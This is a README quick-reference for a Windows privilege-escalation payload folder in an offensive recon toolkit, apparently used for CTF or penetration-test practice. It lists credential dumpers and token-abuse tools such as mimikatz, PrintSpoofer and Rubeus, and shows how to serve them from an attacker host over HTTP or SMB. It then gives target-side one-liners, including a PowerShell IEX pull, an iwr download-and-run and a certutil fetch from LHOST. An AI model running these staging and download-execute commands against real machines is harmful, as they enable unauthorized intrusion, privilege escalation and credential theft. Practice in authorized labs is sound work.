# privesc-win — syntax quickref

This folder is populated by the `privesc-win` stage of `winrecon.sh`. It stages Windows triage/privesc payloads so you can serve them to a shell on target.

See `../../modules/privesc-win.sh` for the exact fetch list.

## Populate the bundle

```sh
./winrecon.sh -t <ip> privesc-win       # idempotent — only fetches what's missing
```

What lands here:
- Enumerators: `winPEASx64.exe`, `winPEASany.exe`, `winPEAS.bat`, `winPEAS.ps1`, `PowerUp.ps1`, `PowerView.ps1`, `Seatbelt.exe`, `SharpUp.exe`, `JAWS.ps1`, `Watson.exe`, `accesschk.exe`
- Collectors/dumpers: `SharpHound.exe`, `procdump.exe`, `Invoke-Mimikatz.ps1`, `mimikatz.exe` (zip)
- Token/privilege abuse: `PrintSpoofer64.exe`, `PrintSpoofer32.exe`, `GodPotato-NET4.exe`, `GodPotato-NET2.exe`, `SigmaPotato.exe`, `RunasCs.exe`, `rubeus.exe`
- Utility: `nc.exe`, `chisel.exe`, `plink.exe`

## Serve

Pick one and leave it running on the attacker host:

```sh
cd /home/D3xt3R/Workspace/CTF/win-recon/payloads/privesc-win
python3 -m http.server 4444

# or anonymous SMB share
impacket-smbserver SHARE . -smb2support
```

## Target-side one-liners

The exact invocations are printed by `./winrecon.sh -t T privesc-win` and also live in `../../loot/<target>/latest/privesc-win.log`. Rough shapes:

```powershell
# PowerShell IEX pull
IEX(New-Object Net.WebClient).DownloadString('http://LHOST:4444/PowerUp.ps1'); Invoke-AllChecks

# Download+run EXE
iwr http://LHOST:4444/winPEASx64.exe -o C:\Users\Public\p.exe; C:\Users\Public\p.exe quiet notcolor

# certutil (no PowerShell)
certutil -urlcache -split -f http://LHOST:4444/winPEASx64.exe C:\Users\Public\p.exe

# SMB fetch
copy \\LHOST\SHARE\winPEASx64.exe C:\Users\Public\p.exe
```

## Harvest Bucket B binaries into here

After building something under `payloads/{4,5,6}-target-win-*` with that repo's `build-kali.sh`, copy the output here so your serve picks it up automatically:

```sh
cp /opt/win-recon/payloads/4-target-win-lowpriv/*/target/x86_64-pc-windows-gnu/release/*.exe \
   /opt/win-recon/payloads/privesc-win/
cp /opt/win-recon/payloads/4-target-win-lowpriv/*/*.exe \
   /opt/win-recon/payloads/privesc-win/
```
